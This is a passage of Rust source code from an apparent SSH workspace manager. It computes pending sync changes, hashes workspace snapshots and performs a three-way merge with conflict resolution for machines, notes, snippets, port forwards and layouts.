                    entity_kind: "group".to_string(),
                    entity_id: id.to_string(),
                    entity_name: lg.name.clone(),
                    action: "added".to_string(),
                    detail: "group".to_string(),
                }),
                (Some(bg), None) => changes.push(PendingSyncChange {
                    id: format!("group:{id}"),
                    scope: "machines".to_string(),
                    entity_kind: "group".to_string(),
                    entity_id: id.to_string(),
                    entity_name: bg.name.clone(),
                    action: "deleted".to_string(),
                    detail: "group".to_string(),
                }),
                (Some(bg), Some(lg)) if bg != lg => changes.push(PendingSyncChange {
                    id: format!("group:{id}"),
                    scope: "machines".to_string(),
                    entity_kind: "group".to_string(),
                    entity_id: id.to_string(),
                    entity_name: lg.name.clone(),
                    action: "modified".to_string(),
                    detail: "group".to_string(),
                }),
                _ => {}
            }
        }

        // Tags
        let base_tags: BTreeMap<&str, &MachineTag> = base
            .map(|b| b.manifest.tags.iter().map(|t| (t.id.as_str(), t)).collect())
            .unwrap_or_default();
        let local_tags: BTreeMap<&str, &MachineTag> = local
            .manifest
            .tags
            .iter()
            .map(|t| (t.id.as_str(), t))
            .collect();
        let mut tag_ids = BTreeSet::new();
        tag_ids.extend(base_tags.keys().copied());
        tag_ids.extend(local_tags.keys().copied());
        for id in tag_ids {
            match (base_tags.get(id), local_tags.get(id)) {
                (None, Some(lt)) => changes.push(PendingSyncChange {
                    id: format!("tag:{id}"),
                    scope: "machines".to_string(),
                    entity_kind: "tag".to_string(),
                    entity_id: id.to_string(),
                    entity_name: lt.name.clone(),
                    action: "added".to_string(),
                    detail: "tag".to_string(),
                }),
                (Some(bt), None) => changes.push(PendingSyncChange {
                    id: format!("tag:{id}"),
                    scope: "machines".to_string(),
                    entity_kind: "tag".to_string(),
                    entity_id: id.to_string(),
                    entity_name: bt.name.clone(),
                    action: "deleted".to_string(),
                    detail: "tag".to_string(),
                }),
                (Some(bt), Some(lt)) if bt != lt => changes.push(PendingSyncChange {
                    id: format!("tag:{id}"),
                    scope: "machines".to_string(),
                    entity_kind: "tag".to_string(),
                    entity_id: id.to_string(),
                    entity_name: lt.name.clone(),
                    action: "modified".to_string(),
                    detail: "tag".to_string(),
                }),
                _ => {}
            }
        }

        // Machines
        let mut machine_ids = BTreeSet::new();
        if let Some(b) = base {
            machine_ids.extend(b.machines.keys().cloned());
        }
        machine_ids.extend(local.machines.keys().cloned());
        for id in machine_ids {
            if id.starts_with("sshcfg:") {
                continue;
            }
            let b = base.and_then(|s| s.machines.get(&id));
            let l = local.machines.get(&id);
            match (b, l) {
                (None, Some(lm)) => changes.push(PendingSyncChange {
                    id: format!("machine:{id}"),
                    scope: "machines".to_string(),
                    entity_kind: "machine".to_string(),
                    entity_id: id.clone(),
                    entity_name: if lm.alias.is_empty() { lm.hostname.clone() } else { lm.alias.clone() },
                    action: "added".to_string(),
                    detail: format!("{}:{}", lm.hostname, lm.port),
                }),
                (Some(bm), None) => changes.push(PendingSyncChange {
                    id: format!("machine:{id}"),
                    scope: "machines".to_string(),
                    entity_kind: "machine".to_string(),
                    entity_id: id.clone(),
                    entity_name: if bm.alias.is_empty() { bm.hostname.clone() } else { bm.alias.clone() },
                    action: "deleted".to_string(),
                    detail: format!("{}:{}", bm.hostname, bm.port),
                }),
                (Some(bm), Some(lm)) => {
                    let mut bm_norm = bm.clone();
                    bm_norm.tags = normalize_tags(&bm_norm.tags);
                    let mut lm_norm = lm.clone();
                    lm_norm.tags = normalize_tags(&lm_norm.tags);
                    if bm_norm != lm_norm {
                        changes.push(PendingSyncChange {
                            id: format!("machine:{id}"),
                            scope: "machines".to_string(),
                            entity_kind: "machine".to_string(),
                            entity_id: id.clone(),
                            entity_name: if lm.alias.is_empty() { lm.hostname.clone() } else { lm.alias.clone() },
                            action: "modified".to_string(),
                            detail: diff_machine_field_names(&bm_norm, &lm_norm),
                        });
                    }
                }
                (None, None) => {}
            }
        }
    }

    if eff.notes {
        let mut note_ids = BTreeSet::new();
        if let Some(b) = base {
            note_ids.extend(b.notes.keys().cloned());
        }
        note_ids.extend(local.notes.keys().cloned());
        for id in note_ids {
            if id.starts_with("sshcfg:") {
                continue;
            }
            let b_note = base
                .and_then(|s| s.notes.get(&id))
                .map(|s| normalize_note_markdown(s))
                .filter(|s| !s.is_empty());
            let l_note = local
                .notes
                .get(&id)
                .map(|s| normalize_note_markdown(s))
                .filter(|s| !s.is_empty());
            if b_note == l_note {
                continue;
            }
            let name = local
                .machines
                .get(&id)
                .or_else(|| base.and_then(|s| s.machines.get(&id)))
                .map(|m| if m.alias.is_empty() { m.hostname.clone() } else { m.alias.clone() })
                .unwrap_or_else(|| id.clone());
            match (b_note, l_note) {
                (None, Some(ln)) => changes.push(PendingSyncChange {
                    id: format!("note:{id}"),
                    scope: "notes".to_string(),
                    entity_kind: "note".to_string(),
                    entity_id: id,
                    entity_name: name,
                    action: "added".to_string(),
                    detail: format!("{} chars", ln.chars().count()),
                }),
                (Some(_), None) => changes.push(PendingSyncChange {
                    id: format!("note:{id}"),
                    scope: "notes".to_string(),
                    entity_kind: "note".to_string(),
                    entity_id: id,
                    entity_name: name,
                    action: "deleted".to_string(),
                    detail: "note removed".to_string(),
                }),
                (Some(bn), Some(ln)) => changes.push(PendingSyncChange {
                    id: format!("note:{id}"),
                    scope: "notes".to_string(),
                    entity_kind: "note".to_string(),
                    entity_id: id,
                    entity_name: name,
                    action: "modified".to_string(),
                    detail: diff_note_detail(&ln, &bn),
                }),
                (None, None) => {}
            }
        }
    }

    if eff.topologies {
        let mut topo_ids = BTreeSet::new();
        if let Some(b) = base {
            topo_ids.extend(b.topologies.keys().cloned());
        }
        topo_ids.extend(local.topologies.keys().cloned());
        for id in topo_ids {
            let b = base.and_then(|s| s.topologies.get(&id));
            let l = local.topologies.get(&id);
            match (b, l) {
                (None, Some(lt)) => changes.push(PendingSyncChange {
                    id: format!("topology:{id}"),
                    scope: "topologies".to_string(),
                    entity_kind: "topology".to_string(),
                    entity_id: id,
                    entity_name: lt.name.clone(),
                    action: "added".to_string(),
                    detail: format!("{} nodes, {} edges", lt.nodes.len(), lt.edges.len()),
                }),
                (Some(bt), None) => changes.push(PendingSyncChange {
                    id: format!("topology:{id}"),
                    scope: "topologies".to_string(),
                    entity_kind: "topology".to_string(),
                    entity_id: id,
                    entity_name: bt.name.clone(),
                    action: "deleted".to_string(),
                    detail: format!("{} nodes, {} edges", bt.nodes.len(), bt.edges.len()),
                }),
                (Some(bt), Some(lt)) if !topology_content_eq(bt, lt) => {
                    changes.push(PendingSyncChange {
                        id: format!("topology:{id}"),
                        scope: "topologies".to_string(),
                        entity_kind: "topology".to_string(),
                        entity_id: id,
                        entity_name: lt.name.clone(),
                        action: "modified".to_string(),
                        detail: format!("{} nodes, {} edges", lt.nodes.len(), lt.edges.len()),
                    });
                }
                _ => {}
            }
        }
    }

    if eff.snippets {
        let base_pkgs: BTreeMap<&str, &SnippetPackage> = base
            .map(|b| {
                b.manifest
                    .snippet_packages
                    .iter()
                    .map(|p| (p.id.as_str(), p))
                    .collect()
            })
            .unwrap_or_default();
        let local_pkgs: BTreeMap<&str, &SnippetPackage> = local
            .manifest
            .snippet_packages
            .iter()
            .map(|p| (p.id.as_str(), p))
            .collect();
        let mut pkg_ids = BTreeSet::new();
        pkg_ids.extend(base_pkgs.keys().copied());
        pkg_ids.extend(local_pkgs.keys().copied());
        for id in pkg_ids {
            match (base_pkgs.get(id), local_pkgs.get(id)) {
                (None, Some(lp)) => changes.push(PendingSyncChange {
                    id: format!("pkg:{id}"),
                    scope: "snippets".to_string(),
                    entity_kind: "snippetPackage".to_string(),
                    entity_id: id.to_string(),
                    entity_name: lp.name.clone(),
                    action: "added".to_string(),
                    detail: "package".to_string(),
                }),
                (Some(bp), None) => changes.push(PendingSyncChange {
                    id: format!("pkg:{id}"),
                    scope: "snippets".to_string(),
                    entity_kind: "snippetPackage".to_string(),
                    entity_id: id.to_string(),
                    entity_name: bp.name.clone(),
                    action: "deleted".to_string(),
                    detail: "package".to_string(),
                }),
                (Some(bp), Some(lp)) if bp != lp => changes.push(PendingSyncChange {
                    id: format!("pkg:{id}"),
                    scope: "snippets".to_string(),
                    entity_kind: "snippetPackage".to_string(),
                    entity_id: id.to_string(),
                    entity_name: lp.name.clone(),
                    action: "modified".to_string(),
                    detail: "package".to_string(),
                }),
                _ => {}
            }
        }

        let mut snip_ids = BTreeSet::new();
        if let Some(b) = base {
            snip_ids.extend(b.snippets.keys().cloned());
        }
        snip_ids.extend(local.snippets.keys().cloned());
        for id in snip_ids {
            let b = base.and_then(|s| s.snippets.get(&id));
            let l = local.snippets.get(&id);
            match (b, l) {
                (None, Some(ls)) => changes.push(PendingSyncChange {
                    id: format!("snippet:{id}"),
                    scope: "snippets".to_string(),
                    entity_kind: "snippet".to_string(),
                    entity_id: id,
                    entity_name: ls.name.clone(),
                    action: "added".to_string(),
                    detail: "snippet".to_string(),
                }),
                (Some(bs), None) => changes.push(PendingSyncChange {
                    id: format!("snippet:{id}"),
                    scope: "snippets".to_string(),
                    entity_kind: "snippet".to_string(),
                    entity_id: id,
                    entity_name: bs.name.clone(),
                    action: "deleted".to_string(),
                    detail: "snippet".to_string(),
                }),
                (Some(bs), Some(ls)) if bs != ls => changes.push(PendingSyncChange {
                    id: format!("snippet:{id}"),
                    scope: "snippets".to_string(),
                    entity_kind: "snippet".to_string(),
                    entity_id: id,
                    entity_name: ls.name.clone(),
                    action: "modified".to_string(),
                    detail: "snippet".to_string(),
                }),
                _ => {}
            }
        }
    }

    if eff.port_forwards {
        let mut pf_ids = BTreeSet::new();
        if let Some(b) = base {
            pf_ids.extend(b.port_forwards.keys().cloned());
        }
        pf_ids.extend(local.port_forwards.keys().cloned());
        for id in pf_ids {
            let b = base.and_then(|s| s.port_forwards.get(&id));
            let l = local.port_forwards.get(&id);
            match (b, l) {
                (None, Some(lp)) => changes.push(PendingSyncChange {
                    id: format!("pf:{id}"),
                    scope: "portForwards".to_string(),
                    entity_kind: "portForward".to_string(),
                    entity_id: id,
                    entity_name: lp.name.clone(),
                    action: "added".to_string(),
                    detail: format!("{} :{}", lp.mode, lp.local_port),
                }),
                (Some(bp), None) => changes.push(PendingSyncChange {
                    id: format!("pf:{id}"),
                    scope: "portForwards".to_string(),
                    entity_kind: "portForward".to_string(),
                    entity_id: id,
                    entity_name: bp.name.clone(),
                    action: "deleted".to_string(),
                    detail: format!("{} :{}", bp.mode, bp.local_port),
                }),
                (Some(bp), Some(lp)) if bp != lp => changes.push(PendingSyncChange {
                    id: format!("pf:{id}"),
                    scope: "portForwards".to_string(),
                    entity_kind: "portForward".to_string(),
                    entity_id: id,
                    entity_name: lp.name.clone(),
                    action: "modified".to_string(),
                    detail: format!("{} :{}", lp.mode, lp.local_port),
                }),
                _ => {}
            }
        }
    }

    if eff.layouts {
        let mut layout_ids = BTreeSet::new();
        if let Some(b) = base {
            layout_ids.extend(b.layouts.keys().cloned());
        }
        layout_ids.extend(local.layouts.keys().cloned());
        for id in layout_ids {
            let b = base.and_then(|s| s.layouts.get(&id));
            let l = local.layouts.get(&id);
            match (b, l) {
                (None, Some(ll)) => changes.push(PendingSyncChange {
                    id: format!("layout:{id}"),
                    scope: "layouts".to_string(),
                    entity_kind: "layout".to_string(),
                    entity_id: id,
                    entity_name: ll.name.clone(),
                    action: "added".to_string(),
                    detail: format!("{} tabs", ll.tabs.len()),
                }),
                (Some(bl), None) => changes.push(PendingSyncChange {
                    id: format!("layout:{id}"),
                    scope: "layouts".to_string(),
                    entity_kind: "layout".to_string(),
                    entity_id: id,
                    entity_name: bl.name.clone(),
                    action: "deleted".to_string(),
                    detail: format!("{} tabs", bl.tabs.len()),
                }),
                (Some(bl), Some(ll)) if bl != ll => changes.push(PendingSyncChange {
                    id: format!("layout:{id}"),
                    scope: "layouts".to_string(),
                    entity_kind: "layout".to_string(),
                    entity_id: id,
                    entity_name: ll.name.clone(),
                    action: "modified".to_string(),
                    detail: format!("{} tabs", ll.tabs.len()),
                }),
                _ => {}
            }
        }
    }

    changes
}

pub fn compute_workspace_sync_status(
    ws_meta: &WorkspaceMeta,
    custom_hosts: &[HostEntry],
    resources: &ResourcesStoreData,
    base_snap: Option<&CanonicalWorkspaceSnapshot>,
) -> Result<WorkspaceSyncStatus, String> {
    use sha2::{Digest, Sha256};

    let read_only = match &ws_meta.sync {
        crate::workspace_store::WorkspaceSyncConfig::LocalOnly => false,
        crate::workspace_store::WorkspaceSyncConfig::Git(cfg) => cfg.read_only,
        crate::workspace_store::WorkspaceSyncConfig::SharedFolder(cfg) => cfg.read_only,
    };
    let scopes = ws_meta.sync.effective_scopes();
    let mut local = extract_workspace_snapshot(ws_meta, custom_hosts, resources);
    let changes = compute_pending_sync_changes(&local, base_snap, &scopes);

    // Exclude manifest name/remark/workspace_id so local workspace label never shifts hash
    local.manifest.name.clear();
    local.manifest.remark.clear();
    local.manifest.workspace_id.clear();
    let local_files = snapshot_to_scoped_files(&local, &scopes)?;

    let mut hasher = Sha256::new();
    for (path, content) in &local_files {
        hasher.update(path.as_bytes());
        hasher.update([0u8]);
        hasher.update(content.as_bytes());
        hasher.update([0u8]);
    }
    let local_hash: String = hasher
        .finalize()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();

    Ok(WorkspaceSyncStatus {
        pending_changes: changes.len(),
        local_hash,
        read_only,
        changes,
        has_base: base_snap.is_some(),
    })
}

#[async_trait::async_trait]
pub trait SyncTransport: Send + Sync {
    async fn test_connection(&self) -> Result<TransportTestResult, String>;
    async fn pull_snapshot(&self) -> Result<RemotePullResult, String>;
    async fn push_snapshot(
        &self,
        files: &BTreeMap<String, String>,
        commit_message: &str,
    ) -> Result<TransportPushResult, String>;
}

pub fn default_sync_state_dir() -> PathBuf {
    crate::host_store::app_config_dir().join("sync_state")
}

pub fn base_snapshot_path_in(dir: &Path, workspace_id: &str) -> Result<PathBuf, String> {
    let encoded = encode_fs_id(workspace_id)?;
    Ok(dir.join(format!("{encoded}.base.json")))
}

pub fn load_base_snapshot_at(dir: &Path, workspace_id: &str) -> Option<CanonicalWorkspaceSnapshot> {
    let path = base_snapshot_path_in(dir, workspace_id).ok()?;
    let raw = std::fs::read_to_string(path).ok()?;
    serde_json::from_str::<CanonicalWorkspaceSnapshot>(&raw).ok()
}

pub fn save_base_snapshot_at(
    dir: &Path,
    workspace_id: &str,
    snapshot: &CanonicalWorkspaceSnapshot,
) -> Result<(), String> {
    std::fs::create_dir_all(dir).map_err(|e| e.to_string())?;
    let path = base_snapshot_path_in(dir, workspace_id)?;
    let json = to_canonical_json(snapshot)?;
    std::fs::write(path, json).map_err(|e| e.to_string())
}

pub fn delete_base_snapshot_at(dir: &Path, workspace_id: &str) -> Result<(), String> {
    if let Ok(path) = base_snapshot_path_in(dir, workspace_id) {
        if path.exists() {
            std::fs::remove_file(path).map_err(|e| e.to_string())?;
        }
    }
    Ok(())
}

fn preview_text(raw: &str) -> String {
    let clean = raw.replace('\n', " ").trim().to_string();
    if clean.chars().count() > 140 {
        let mut s: String = clean.chars().take(137).collect();
        s.push_str("...");
        s
    } else {
        clean
    }
}

fn preview_json<T: Serialize>(value: &T) -> String {
    serde_json::to_string(value)
        .map(|s| preview_text(&s))
        .unwrap_or_default()
}

fn machine_to_field_map(m: &SharedMachineRecord) -> BTreeMap<String, Value> {
    let mut normalized = m.clone();
    normalized.tags = normalize_tags(&normalized.tags);
    match serde_json::to_value(&normalized) {
        Ok(Value::Object(map)) => map.into_iter().collect(),
        _ => BTreeMap::new(),
    }
}

fn field_map_to_machine(map: &BTreeMap<String, Value>) -> Option<SharedMachineRecord> {
    let mut obj = Map::new();
    for (k, v) in map {
        obj.insert(k.clone(), v.clone());
    }
    serde_json::from_value(Value::Object(obj)).ok()
}

fn value_preview(v: Option<&Value>) -> String {
    match v {
        None | Some(Value::Null) => "(empty)".to_string(),
        Some(Value::String(s)) => preview_text(s),
        Some(other) => preview_text(&other.to_string()),
    }
}

fn merge_entity_map<T: Clone + PartialEq + Serialize>(
    base_map: Option<&BTreeMap<String, T>>,
    local_map: &BTreeMap<String, T>,
    remote_map: &BTreeMap<String, T>,
    kind: SyncConflictKind,
    id_prefix: &str,
    allow_keep_both_copy: bool,
    entity_name: impl Fn(&T) -> String,
    resolutions: &BTreeMap<String, SyncConflictResolutionChoice>,
    clone_with_new_id: Option<impl Fn(&T) -> T>,
    entity_id_of: impl Fn(&T) -> String,
    conflicts: &mut Vec<SyncConflict>,
    summary: &mut SyncSummary,
    has_local_push: &mut bool,
) -> BTreeMap<String, T> {
    let mut all_ids = BTreeSet::new();
    if let Some(b) = base_map {
        all_ids.extend(b.keys().cloned());
    }
    all_ids.extend(local_map.keys().cloned());
    all_ids.extend(remote_map.keys().cloned());

    let mut merged = BTreeMap::new();
    for id in all_ids {
        let b = base_map.and_then(|m| m.get(&id));
        let l = local_map.get(&id);
        let r = remote_map.get(&id);

        match (b, l, r) {
            (_, None, None) => {}
            (None, Some(lv), None) => {
                merged.insert(id, lv.clone());
                *has_local_push = true;
                summary.pushed += 1;
            }
            (None, None, Some(rv)) => {
                merged.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (_, Some(lv), Some(rv)) if lv == rv => {
                merged.insert(id, lv.clone());
            }
            (Some(bv), Some(lv), Some(rv)) if lv == bv => {
                merged.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (Some(bv), Some(lv), Some(rv)) if rv == bv => {
                merged.insert(id, lv.clone());
                *has_local_push = true;
                summary.pushed += 1;
            }
            (Some(bv), Some(lv), None) if lv == bv => {
                summary.deleted += 1;
            }
            (Some(bv), None, Some(rv)) if rv == bv => {
                *has_local_push = true;
                summary.deleted += 1;
            }
            (b_opt, l_opt, r_opt) => {
                let conflict_id = format!("{id_prefix}:{id}");
                let name = l_opt
                    .or(r_opt)
                    .or(b_opt)
                    .map(&entity_name)
                    .unwrap_or_else(|| id.clone());
                if let Some(choice) = resolutions.get(&conflict_id) {
                    match choice {
                        SyncConflictResolutionChoice::KeepLocal => {
                            if let Some(lv) = l_opt {
                                merged.insert(id, lv.clone());
                            }
                            *has_local_push = true;
                            summary.pushed += 1;
                        }
                        SyncConflictResolutionChoice::TakeRemote => {
                            if let Some(rv) = r_opt {
                                merged.insert(id, rv.clone());
                            } else {
                                summary.deleted += 1;
                            }
                        }
                        SyncConflictResolutionChoice::KeepBothCopy => {
                            if let Some(rv) = r_opt {
                                merged.insert(id.clone(), rv.clone());
                            }
                            if let (Some(lv), Some(cloner)) = (l_opt, clone_with_new_id.as_ref()) {
                                let copy = cloner(lv);
                                let copy_id = entity_id_of(&copy);
                                merged.insert(copy_id, copy);
                                *has_local_push = true;
                                summary.pushed += 1;
                            }
                        }
                    }
                } else {
                    conflicts.push(SyncConflict {
                        id: conflict_id,
                        kind: kind.clone(),
                        entity_id: id.clone(),
                        entity_name: name,
                        field: None,
                        local_preview: l_opt
                            .map(preview_json)
                            .unwrap_or_else(|| "(deleted)".to_string()),
                        remote_preview: r_opt
                            .map(preview_json)
                            .unwrap_or_else(|| "(deleted)".to_string()),
                        allow_keep_both_copy: allow_keep_both_copy
                            && l_opt.is_some()
                            && r_opt.is_some(),
                    });
                    if let Some(rv) = r_opt {
                        merged.insert(id, rv.clone());
                    }
                }
            }
        }
    }
    merged
}

fn merge_manifest_vec<T: Clone + PartialEq + Serialize>(
    base_vec: Option<&[T]>,
    local_vec: &[T],
    remote_vec: &[T],
    id_of: impl Fn(&T) -> &str,
    name_of: impl Fn(&T) -> String,
    collection_prefix: &str,
    resolutions: &BTreeMap<String, SyncConflictResolutionChoice>,
    conflicts: &mut Vec<SyncConflict>,
    summary: &mut SyncSummary,
    has_local_push: &mut bool,
) -> Vec<T> {
    let base_map: Option<BTreeMap<String, T>> =
        base_vec.map(|v| v.iter().map(|i| (id_of(i).to_string(), i.clone())).collect());
    let local_map: BTreeMap<String, T> = local_vec
        .iter()
        .map(|i| (id_of(i).to_string(), i.clone()))
        .collect();
    let remote_map: BTreeMap<String, T> = remote_vec
        .iter()
        .map(|i| (id_of(i).to_string(), i.clone()))
        .collect();

    let dummy_clone: Option<fn(&T) -> T> = None;
    let merged_map = merge_entity_map(
        base_map.as_ref(),
        &local_map,
        &remote_map,
        SyncConflictKind::ManifestItem,
        collection_prefix,
        false,
        name_of,
        resolutions,
        dummy_clone,
        |i| id_of(i).to_string(),
        conflicts,
        summary,
        has_local_push,
    );
    merged_map.into_values().collect()
}

fn merge_3way_scoped_internal(
    base: Option<&CanonicalWorkspaceSnapshot>,
    local: &CanonicalWorkspaceSnapshot,
    remote: &CanonicalWorkspaceSnapshot,
    scopes: &SyncScopeConfig,
    resolutions: &BTreeMap<String, SyncConflictResolutionChoice>,
) -> MergeOutcome {
    let eff = scopes.effective();
    let mut conflicts = Vec::new();
    let mut summary = SyncSummary::default();
    let mut has_local_push = false;

    // 1. Manifest collections (groups, tags, snippet_packages) merged by ID
    let groups = if eff.machines {
        merge_manifest_vec(
            base.map(|b| b.manifest.groups.as_slice()),
            &local.manifest.groups,
            &remote.manifest.groups,
            |g| g.id.as_str(),
            |g| g.name.clone(),
            "manifest:group",
            resolutions,
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        )
    } else {
        remote.manifest.groups.clone()
    };
    let tags = if eff.machines {
        merge_manifest_vec(
            base.map(|b| b.manifest.tags.as_slice()),
            &local.manifest.tags,
            &remote.manifest.tags,
            |t| t.id.as_str(),
            |t| t.name.clone(),
            "manifest:tag",
            resolutions,
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        )
    } else {
        remote.manifest.tags.clone()
    };
    let snippet_packages = if eff.snippets {
        merge_manifest_vec(
            base.map(|b| b.manifest.snippet_packages.as_slice()),
            &local.manifest.snippet_packages,
            &remote.manifest.snippet_packages,
            |p| p.id.as_str(),
            |p| p.name.clone(),
            "manifest:pkg",
            resolutions,
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        )
    } else {
        remote.manifest.snippet_packages.clone()
    };

    let manifest = SharedWorkspaceManifest {
        schema_version: WORKSPACE_SCHEMA_VERSION,
        workspace_id: local.manifest.workspace_id.clone(),
        name: if !remote.manifest.name.trim().is_empty() {
            remote.manifest.name.clone()
        } else {
            local.manifest.name.clone()
        },
        remark: if !remote.manifest.remark.trim().is_empty() {
            remote.manifest.remark.clone()
        } else {
            local.manifest.remark.clone()
        },
        groups,
        tags,
        snippet_packages,
    };

    // 2. Machines: field-level 3-way merge
    let mut machine_ids = BTreeSet::new();
    if eff.machines {
        if let Some(b) = base {
            machine_ids.extend(b.machines.keys().cloned());
        }
        machine_ids.extend(local.machines.keys().cloned());
        machine_ids.extend(remote.machines.keys().cloned());
    }

    let mut merged_machines = if eff.machines {
        BTreeMap::new()
    } else {
        remote.machines.clone()
    };
    for id in machine_ids {
        if id.starts_with("sshcfg:") {
            continue;
        }
        let b = base.and_then(|s| s.machines.get(&id));
        let l = local.machines.get(&id);
        let r = remote.machines.get(&id);

        match (b, l, r) {
            (_, None, None) => {}
            (None, Some(lv), None) => {
                merged_machines.insert(id, lv.clone());
                has_local_push = true;
                summary.pushed += 1;
            }
            (None, None, Some(rv)) => {
                merged_machines.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (_, Some(lv), Some(rv)) if lv == rv => {
                merged_machines.insert(id, lv.clone());
            }
            (Some(bv), Some(lv), Some(rv)) if lv == bv => {
                merged_machines.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (Some(bv), Some(lv), Some(rv)) if rv == bv => {
                merged_machines.insert(id, lv.clone());
                has_local_push = true;
                summary.pushed += 1;
            }
            (Some(bv), Some(lv), None) if lv == bv => {
                summary.deleted += 1;
            }
            (Some(bv), None, Some(rv)) if rv == bv => {
                has_local_push = true;
                summary.deleted += 1;
            }
            (Some(_), Some(lv), None) | (Some(_), None, Some(lv)) if b.is_some() => {
                let is_local_present = l.is_some();
                let conflict_id = format!("machine:delete:{id}");
                let name = lv.alias.clone();
                if let Some(choice) = resolutions.get(&conflict_id) {
                    match choice {
                        SyncConflictResolutionChoice::KeepLocal => {
                            if let Some(keep) = l {
                                merged_machines.insert(id, keep.clone());
                                has_local_push = true;
                                summary.pushed += 1;
                            } else {
                                has_local_push = true;
                                summary.deleted += 1;
                            }
                        }
                        SyncConflictResolutionChoice::TakeRemote
                        | SyncConflictResolutionChoice::KeepBothCopy => {
                            if let Some(keep) = r {
                                merged_machines.insert(id, keep.clone());
                            } else {
                                summary.deleted += 1;
                            }
                        }
                    }
                } else {
                    conflicts.push(SyncConflict {
                        id: conflict_id,
                        kind: SyncConflictKind::MachineDelete,
                        entity_id: id.clone(),
                        entity_name: name,
                        field: None,
                        local_preview: if is_local_present {
                            preview_json(lv)
                        } else {
                            "(deleted)".to_string()
                        },
                        remote_preview: if is_local_present {
                            "(deleted)".to_string()
                        } else {
                            preview_json(lv)
                        },
                        allow_keep_both_copy: false,
                    });
                    if let Some(keep) = r {
                        merged_machines.insert(id, keep.clone());
                    }
                }
            }
            (b_opt, Some(lv), Some(rv)) => {
                let b_fields = b_opt.map(machine_to_field_map).unwrap_or_default();
                let l_fields = machine_to_field_map(lv);
                let r_fields = machine_to_field_map(rv);
                let mut all_fields = BTreeSet::new();
                all_fields.extend(b_fields.keys().cloned());
                all_fields.extend(l_fields.keys().cloned());
                all_fields.extend(r_fields.keys().cloned());

                let mut out_fields = BTreeMap::new();
                let mut local_took_field = false;
                let mut remote_took_field = false;

                for field in all_fields {
                    let bv = b_fields.get(&field);
                    let lv_f = l_fields.get(&field);
                    let rv_f = r_fields.get(&field);

                    if lv_f == rv_f {
                        if let Some(v) = lv_f {
                            out_fields.insert(field, v.clone());
                        }
                    } else if b_opt.is_some() && lv_f == bv {
                        if let Some(v) = rv_f {
                            out_fields.insert(field, v.clone());
                        }
                        remote_took_field = true;
                    } else if b_opt.is_some() && rv_f == bv {
                        if let Some(v) = lv_f {
                            out_fields.insert(field, v.clone());
                        }
                        local_took_field = true;
                    } else {
                        let conflict_id = format!("machine:field:{id}:{field}");
                        if let Some(choice) = resolutions.get(&conflict_id) {
                            match choice {
                                SyncConflictResolutionChoice::KeepLocal => {
                                    if let Some(v) = lv_f {
                                        out_fields.insert(field, v.clone());
                                    }
                                    has_local_push = true;
                                    local_took_field = true;
                                }
                                SyncConflictResolutionChoice::TakeRemote
                                | SyncConflictResolutionChoice::KeepBothCopy => {
                                    if let Some(v) = rv_f {
                                        out_fields.insert(field, v.clone());
                                    }
                                    remote_took_field = true;
                                }
                            }
                        } else {
                            conflicts.push(SyncConflict {
                                id: conflict_id,
                                kind: SyncConflictKind::MachineField,
                                entity_id: id.clone(),
                                entity_name: if !lv.alias.is_empty() {
                                    lv.alias.clone()
                                } else {
                                    rv.alias.clone()
                                },
                                field: Some(field.clone()),
                                local_preview: value_preview(lv_f),
                                remote_preview: value_preview(rv_f),
                                allow_keep_both_copy: false,
                            });
                            if let Some(v) = rv_f {
                                out_fields.insert(field, v.clone());
                            }
                        }
                    }
                }

                if local_took_field && remote_took_field {
                    summary.auto_merged += 1;
                    has_local_push = true;
                } else if local_took_field {
                    has_local_push = true;
                    summary.pushed += 1;
                } else if remote_took_field {
                    summary.pulled += 1;
                }

                if let Some(rec) = field_map_to_machine(&out_fields) {
                    merged_machines.insert(id, rec);
                } else {
                    merged_machines.insert(id, rv.clone());
                }
            }
            _ => {}
        }
    }

    // 3. Machine Markdown notes (entity-level; drop notes for deleted machines)
    let mut merged_notes = if eff.notes {
        let dummy_note_clone: Option<fn(&String) -> String> = None;
        let mut notes = merge_entity_map(
            base.map(|b| &b.notes),
            &local.notes,
            &remote.notes,
            SyncConflictKind::MachineNote,
            "note",
            false,
            |_| "Markdown note".to_string(),
            resolutions,
            dummy_note_clone,
            |_| String::new(),
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        );
        notes.retain(|id, text| merged_machines.contains_key(id) && !text.trim().is_empty());
        notes
    } else {
        remote.notes.clone()
    };
    if !eff.notes {
        merged_notes.retain(|_, text| !text.trim().is_empty());
    }

    // 4. Topologies
    let merged_topologies = if eff.topologies {
        merge_entity_map(
            base.map(|b| &b.topologies),
            &local.topologies,
            &remote.topologies,
            SyncConflictKind::Topology,
            "topology",
            true,
            |t| t.name.clone(),
            resolutions,
            Some(|t: &SharedTopologyRecord| {
                let mut copy = t.clone();
                copy.id = format!("topo:{}", uuid::Uuid::new_v4());
                copy.name = format!("{} (Local Copy)", t.name);
                copy
            }),
            |t| t.id.clone(),
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        )
    } else {
        remote.topologies.clone()
    };

    // 5. Snippets
    let merged_snippets = if eff.snippets {
        merge_entity_map(
            base.map(|b| &b.snippets),
            &local.snippets,
            &remote.snippets,
            SyncConflictKind::Snippet,
            "snippet",
            true,
            |s| s.name.clone(),
            resolutions,
            Some(|s: &SharedSnippetRecord| {
                let mut copy = s.clone();
                copy.id = format!("snip:{}", uuid::Uuid::new_v4());
                copy.name = format!("{} (Local Copy)", s.name);
                copy
            }),
            |s| s.id.clone(),
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        )
    } else {
        remote.snippets.clone()
    };

    // 6. Port forwarding rules
    let merged_pfs = if eff.port_forwards {
        let dummy_pf_clone: Option<fn(&SharedPortForwardRecord) -> SharedPortForwardRecord> = None;
        merge_entity_map(
            base.map(|b| &b.port_forwards),
            &local.port_forwards,
            &remote.port_forwards,
            SyncConflictKind::PortForward,
            "pf",
            false,
            |p| p.name.clone(),
            resolutions,
            dummy_pf_clone,
            |p| p.id.clone(),
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        )
    } else {
        remote.port_forwards.clone()
    };

    // 7. Terminal layouts
    let merged_layouts = if eff.layouts {
        merge_entity_map(
            base.map(|b| &b.layouts),
            &local.layouts,
